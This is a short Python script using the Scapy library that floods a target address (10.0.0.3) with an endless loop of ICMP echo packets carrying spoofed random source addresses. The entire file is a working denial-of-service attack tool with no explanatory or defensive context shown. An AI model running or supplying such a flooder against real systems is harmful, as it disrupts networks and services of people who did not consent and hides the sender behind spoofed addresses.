from scapy.all import *
import random

def icmp_flood(target_ip):
    while True:
        ip = IP(src="10.0.0.%d" % random.randint(10, 250), dst=target_ip)
        icmp = ICMP()
        pkt = ip/icmp/Raw(load="PING")
        send(pkt, verbose=False)

if __name__ == "__main__":
    icmp_flood("10.0.0.3")
